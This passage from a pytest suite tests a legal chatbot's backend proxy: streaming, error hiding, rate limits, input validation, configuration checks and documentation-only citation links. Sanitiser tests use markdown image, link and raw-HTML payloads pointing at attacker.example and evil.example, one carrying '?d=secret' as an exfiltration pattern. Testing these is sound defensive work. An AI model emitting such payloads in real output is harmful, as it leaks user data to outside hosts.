        content = "".join(c["choices"][0]["delta"].get("content", "") for c in chunks)
        assert content == "Each party's liability is capped at twelve months of fees[1]." + FOOTER
        assert "SECRET" not in response.text

    async def test_stream_error_frame(self) -> None:
        frames = [{"response_type": "error", "done": True, "content": "SECRET-INTERNAL"}]
        async with client(app_for(FakeUpstream(frames))) as c:
            response = await c.post("/v1/chat/completions", json=completions_body(stream=True), headers=AUTH)
        frames_out = [f for f in response.text.split("\n\n") if f]
        assert json.loads(frames_out[-2][6:])["error"]["type"] == "server_error"
        assert frames_out[-1] == "data: [DONE]" and "SECRET" not in response.text

    async def test_conversation_mapping(self) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            for _ in range(2):
                await c.post(
                    "/v1/chat/completions",
                    json=completions_body(),
                    headers={**AUTH, "x-conversation": "chat-1"},
                )
            await c.post("/v1/chat/completions", json=completions_body(user="user-7"), headers=AUTH)
            await c.post("/v1/chat/completions", json=completions_body(user="user-7"), headers=AUTH)
            await c.post("/v1/chat/completions", json=completions_body(), headers=AUTH)
        assert len(upstream.conversations) == 3  # chat-1, user-7, and one unscoped

    async def test_rate_limit_per_key_across_scopes(self) -> None:
        upstream = FakeUpstream()
        app = app_for(upstream, rate_per_min=1, server_key_rate_per_min=3)
        async with client(app) as c:
            statuses = [
                (
                    await c.post(
                        "/v1/chat/completions",
                        json=completions_body(),
                        headers={**AUTH, "x-conversation": f"s{i}"},
                    )
                ).status_code
                for i in range(5)
            ]
            again = await c.post(
                "/v1/chat/completions", json=completions_body(), headers={**AUTH, "x-conversation": "s0"}
            )
        assert statuses == [200, 200, 200, 429, 429]  # new scopes mint no new key budget
        assert again.status_code == 429 and again.json()["error"]["code"] == "rate_limited"
        assert len(upstream.conversations) == 3

    async def test_concurrent_streams_per_key(self) -> None:
        upstream = FakeUpstream([HANG])
        app = app_for(upstream, server_key_max_streams=2, turn_timeout_s=0.5)
        async with client(app) as c:

            async def post(scope: str) -> httpx.Response:
                headers = {**AUTH, "x-conversation": scope}
                return await c.post(
                    "/v1/chat/completions", json=completions_body(stream=True), headers=headers
                )

            held = [asyncio.create_task(post(f"held-{i}")) for i in range(2)]
            while len(upstream.queries) < 2:
                await asyncio.sleep(0.01)
            refused = await post("third")
            await asyncio.gather(*held)
        assert refused.status_code == 429 and refused.json()["error"]["code"] == "too_many_streams"
        assert len(upstream.queries) == 2

    @pytest.mark.parametrize(
        "raw",
        [
            '{"messages":[{"role":"user","content":"hi"}],"user":"\\ud800"}',
            '{"messages":[{"role":"user","content":"hi"}],"user":"two words"}',
            '{"messages":[{"role":"user","content":"hi"}],"user":"' + "u" * 257 + '"}',
            '{"messages":[{"role":"user","content":"hi"}],"user":7}',
            "[" * 10_000,
        ],
    )
    async def test_invalid_bodies_are_bad_requests(self, raw: str) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await c.post(
                "/v1/chat/completions", content=raw, headers={**AUTH, "content-type": "application/json"}
            )
        assert response.status_code == 400 and upstream.queries == []

    @pytest.mark.parametrize("stream", [False, True])
    async def test_answer_links_are_limited_to_the_docs_site(self, stream: bool) -> None:
        answer = (
            "See ![x](https://attacker.example/p?d=secret), [login](https://attacker.example/phish), "
            f"![logo]({SITE}logo.png), [the MSA]({SITE}contracts/msa/), <img src=https://attacker.example/i> "
            "and <https://attacker.example/auto>.\n\n[ref]: https://attacker.example/r.png\n![a][ref] [1]"
        )
        frames = [
            {"response_type": "answer", "content": answer[:40]},
            {"response_type": "answer", "content": answer[40:]},
            {"response_type": "complete", "data": {"final_content": answer}},
        ]
        async with client(app_for(FakeUpstream(frames))) as c:
            response = await c.post(
                "/v1/chat/completions", json=completions_body(stream=stream), headers=AUTH
            )
        if stream:
            chunks = [json.loads(f[6:]) for f in response.text.split("\n\n") if f and f != "data: [DONE]"]
            content = "".join(c["choices"][0]["delta"].get("content", "") for c in chunks)
        else:
            content = response.json()["choices"][0]["message"]["content"]
        assert content.startswith(  # whatever trailer follows the answer is the BFF's own text
            f"See !x, login, ! [logo]({SITE}logo.png), [the MSA]({SITE}contracts/msa/), "
            "&lt;img src=https://attacker.example/i> and &lt;https://attacker.example/auto>."
            "\n\n[ref] : https://attacker.example/r.png\n![a][ref] [1]"
        )

    @pytest.mark.parametrize("seed", range(60))
    def test_rendered_answers_only_link_to_docs(self, seed: int) -> None:
        """Random model text, cut into random frames, rendered by a real markdown renderer
        (Python-Markdown: inline and reference links, images, autolinks, raw HTML)."""
        rng = random.Random(seed)
        atoms = ["!", "[", "]", "(", ")", ":", "<", ">", " ", "\n", "x", "`", '"', "](", "]:", "![x]"]
        atoms += ["https://evil.example/i", "img src=https://evil.example/i", f"{SITE}p/", "[r]: "]
        text = "".join(rng.choice(atoms) for _ in range(rng.randint(1, 80)))
        cuts = sorted(rng.sample(range(1, len(text)), k=min(len(text) - 1, rng.randint(0, 8))))
        safe = CommonMarkSafe(SITE)
        out = "".join(safe.feed(text[a:b]) for a, b in itertools.pairwise([0, *cuts, len(text)]))
        html = markdown.markdown(out + safe.flush())
        assert "<img" not in html, (text, html)
        structure = {"p", "a", "code", "pre", "em", "strong", "br", "blockquote", "hr", "ul", "ol", "li"}
        assert set(re.findall(r"<(\w+)", html)) <= structure, (text, html)  # no raw HTML
        assert all(url.startswith(SITE) for url in re.findall(r'href="([^"]*)"', html)), (text, html)

    async def test_models(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            response = await c.get("/v1/models", headers=AUTH)
        assert response.json()["data"][0]["id"] == "legalbot"

    async def test_no_user_message(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            response = await c.post(
                "/v1/chat/completions", json={"messages": [{"role": "system", "content": "x"}]}, headers=AUTH
            )
        assert response.status_code == 400 and response.json()["error"]["type"] == "invalid_request_error"


# --------------------------------------------------------------------------- units


class TestUnits:
    @pytest.mark.parametrize(
        ("peer", "xff", "expected"),
        [
            ("203.0.113.1", "198.51.100.9", "203.0.113.1"),  # untrusted peer: header ignored
            ("10.0.0.2", "198.51.100.9", "198.51.100.9"),
            ("10.0.0.2", "1.2.3.4, 198.51.100.9, 10.0.0.3", "198.51.100.9"),  # skip trusted hops
            ("10.0.0.2", "not-an-ip", "10.0.0.2"),
            ("10.0.0.2", None, "10.0.0.2"),
            ("::ffff:203.0.113.5", None, "203.0.113.5"),
            (None, "1.2.3.4", "unknown"),
        ],
    )
    def test_client_ip(self, peer: str | None, xff: str | None, expected: str) -> None:
        assert client_ip(peer, xff, (ipaddress.ip_network("10.0.0.0/8"),)) == expected

    def test_ipv6_rate_key_groups_by_64(self) -> None:
        assert rate_key("2001:db8:1:2:aaaa::1") == rate_key("2001:db8:1:2:bbbb::9") == "2001:db8:1:2::/64"
        assert rate_key("203.0.113.1") == "203.0.113.1"

    def test_rate_keys(self) -> None:
        assert rate_keys("2001:db8:1:2:aaaa::1") == (
            ("2001:db8:1:2::/64", 1),
            ("2001:db8:1::/56", 4),
            ("2001:db8:1::/48", 16),
        )
        assert rate_keys("::ffff:203.0.113.5") == (("203.0.113.5", 1),)
        assert rate_keys("203.0.113.1") == (("203.0.113.1", 1),)

    def test_multi_key_hits_are_all_or_nothing(self) -> None:
        limiter = RateLimiter(per_min=1, per_day=100, clock=lambda: 0.0)
        limiter.hit_many([("narrow-a", 1), ("shared", 2)])
        limiter.hit_many([("narrow-b", 1), ("shared", 2)])
        with pytest.raises(Limited):
            limiter.hit_many([("narrow-c", 1), ("shared", 2)])  # shared is spent...
        limiter.hit("narrow-c")  # ...and narrow-c was not charged for the refusal

    def test_sanitize(self) -> None:
        assert sanitize_message("a\u0000b\u202ec\u2066d\ttab\n\n\n\nend", 100) == "abcd\ttab\n\nend"
        assert sanitize_message("e\u0301", 10) == "\u00e9"  # NFC
        with pytest.raises(InvalidMessage):
            sanitize_message("\x00\x01", 10)
        with pytest.raises(InvalidMessage):
            sanitize_message("abc", 2)


class TestSettings:
    BASE: Final = {"UPSTREAM_MODE": "mock", "DOCS_SITE_URL": "https://docs.example", "BFF_SECRET": "s" * 32}

    def test_parses_and_normalises(self) -> None:
        s = Settings.from_env(
            {
                **self.BASE,
                "ALLOWED_ORIGINS": "https://Chat.Example, http://localhost:8000",
                "TRUSTED_PROXIES": "10.0.0.0/8,127.0.0.1",
                "BFF_SERVER_KEYS": "k" * 24 + "," + "j" * 24,
                "RATE_PER_MIN": "3",
                "LOG_MESSAGE_CONTENT": "false",
            }
        )
        assert s.docs_site_url == "https://docs.example/"
        assert s.allowed_origins == {"https://chat.example", "http://localhost:8000"}
        assert len(s.trusted_proxies) == 2 and len(s.server_keys) == 2 and s.rate_per_min == 3

    @pytest.mark.parametrize(
        "overrides",
        [
            {"ALLOWED_ORIGINS": "*"},
            {"ALLOWED_ORIGINS": "https://*.example"},
            {"ALLOWED_ORIGINS": "https://chat.example/path"},
            {"BFF_SECRET": "short"},
            {"BFF_SERVER_KEYS": "tooshort"},
            {"TRUSTED_PROXIES": "nope"},
            {"RATE_PER_MIN": "0"},
            {"MAX_MESSAGE_CHARS": "5000"},
            {"DOCS_SITE_URL": "docs.example"},
            {"UPSTREAM_MODE": "embed"},
            {"UPSTREAM_MODE": "apikey", "WEKNORA_BASE_URL": "http://w:8080"},
            {"UPSTREAM_MODE": "other"},
        ],
    )
    def test_rejects_unsafe_or_incomplete_config(self, overrides: dict[str, str]) -> None:
        with pytest.raises(SettingsError):
            Settings.from_env({**self.BASE, **overrides})

    @pytest.mark.parametrize("value", ["", "   "])
    def test_blank_variables_mean_the_default(self, value: str) -> None:
        # compose passes ``DISCLAIMER: ${DISCLAIMER:-}``: unset in .env must not mean "no disclaimer"
        s = Settings.from_env({**self.BASE, "DISCLAIMER": value, "LOG_LEVEL": value})
        assert s.disclaimer == DEFAULT_DISCLAIMER and s.log_level == "INFO"

    @pytest.mark.parametrize(
        "turnstile", [{"TURNSTILE_SITE_KEY": "0x4AAAAAAA"}, {"TURNSTILE_SECRET": "0x4AAAAAAA-secret"}]
    )
    def test_turnstile_needs_both_keys(self, turnstile: dict[str, str]) -> None:
        with pytest.raises(SettingsError, match="TURNSTILE_SECRET and TURNSTILE_SITE_KEY"):
            Settings.from_env({**self.BASE, **turnstile})
        both = {"TURNSTILE_SITE_KEY": "0x4AAAAAAA", "TURNSTILE_SECRET": "0x4AAAAAAA-secret"}
        assert Settings.from_env({**self.BASE, **both}).turnstile_secret

    def test_concurrent_turns_stay_below_the_upstream_pool(self) -> None:
        assert Settings.from_env({**self.BASE, "MAX_CONCURRENT_TURNS": "50"}).max_concurrent_turns == 50
        with pytest.raises(SettingsError, match="MAX_CONCURRENT_TURNS"):
            Settings.from_env({**self.BASE, "MAX_CONCURRENT_TURNS": "51"})

    def test_secret_required_outside_mock(self) -> None:
        env = {
            **self.BASE,
            "UPSTREAM_MODE": "apikey",
            "WEKNORA_BASE_URL": "http://w:8080",
            "WEKNORA_API_KEY": "k",
            "WEKNORA_AGENT_ID": "a",
            "WEKNORA_KB_ID": "kb",
        }
        del env["BFF_SECRET"]
        with pytest.raises(SettingsError):
            Settings.from_env(env)


# --------------------------------------------------------------------------- end to end with the fake


class TestFakeWeKnoraEndToEnd:
    async def test_mock_mode_streams_deep_linked_citations(self, tmp_path: Path) -> None:
        fake = pytest.importorskip("legalbot.mock.fake_weknora")
        store_path = tmp_path / "anchor_store.json"
        STORE.save(store_path)
        app = create_app(settings(anchor_store=store_path), store=STORE)
        async with app.router.lifespan_context(app), client(app) as c:
            response = await ask(c, "What is the aggregate liability cap of each party?")
        events = parse_sse(response.text)
        assert events[-1][0] == "done", events[-1]
        citations = events[-1][1]["citations"]
        assert citations, "the fake cites at least one chunk"
        anchors = {
            f"{SITE}contracts/msa/",
            *(f"{SITE}contracts/msa/#{s['id']}" for s in PAGE["sections"] if s["id"]),
        }
        assert all(c["url"] in anchors for c in citations)
        body = without_token(response.text)
        assert fake.THINKING_MARKER not in body
        for leaked in ("<kb", "chunk_id", KNOWLEDGE_ID, "search_knowledge", "session"):
            assert leaked not in body

    async def test_parent_child_chunks_resolve_via_fallbacks(self, tmp_path: Path) -> None:
        """Child chunk ids are absent from tool rows; the BFF must still deep-link them."""
        fake = pytest.importorskip("legalbot.mock.fake_weknora")
        from legalbot.weknora import EmbedClient

        store_path = tmp_path / "anchor_store.json"
        STORE.save(store_path)
        chunking = fake.ChunkingConfig(
            chunk_size=120, chunk_overlap=30, parent_child=True, parent_size=400, child_size=120
        )
        fake_app = fake.create_app(store_path, fake.FakeConfig(chunking=chunking))
        upstream = EmbedClient(
            "http://fake-weknora.invalid",
            fake.DEFAULT_CHANNEL_ID,
            fake.DEFAULT_PUBLISH_TOKEN,
            fake.DEFAULT_ORIGIN,
            transport=httpx.ASGITransport(app=fake_app),
        )
        app = create_app(settings(), store=STORE, upstream=upstream)
        async with client(app) as c:
            response = await ask(c, "What is the aggregate liability cap of each party?")
        await upstream.aclose()
        events = parse_sse(response.text)
        assert events[-1][0] == "done", events[-1]
        urls = [c["url"] for c in events[-1][1]["citations"]]
        assert f"{SITE}contracts/msa/#s9-2" in urls
        assert "[" in events[-1][1]["answer"]
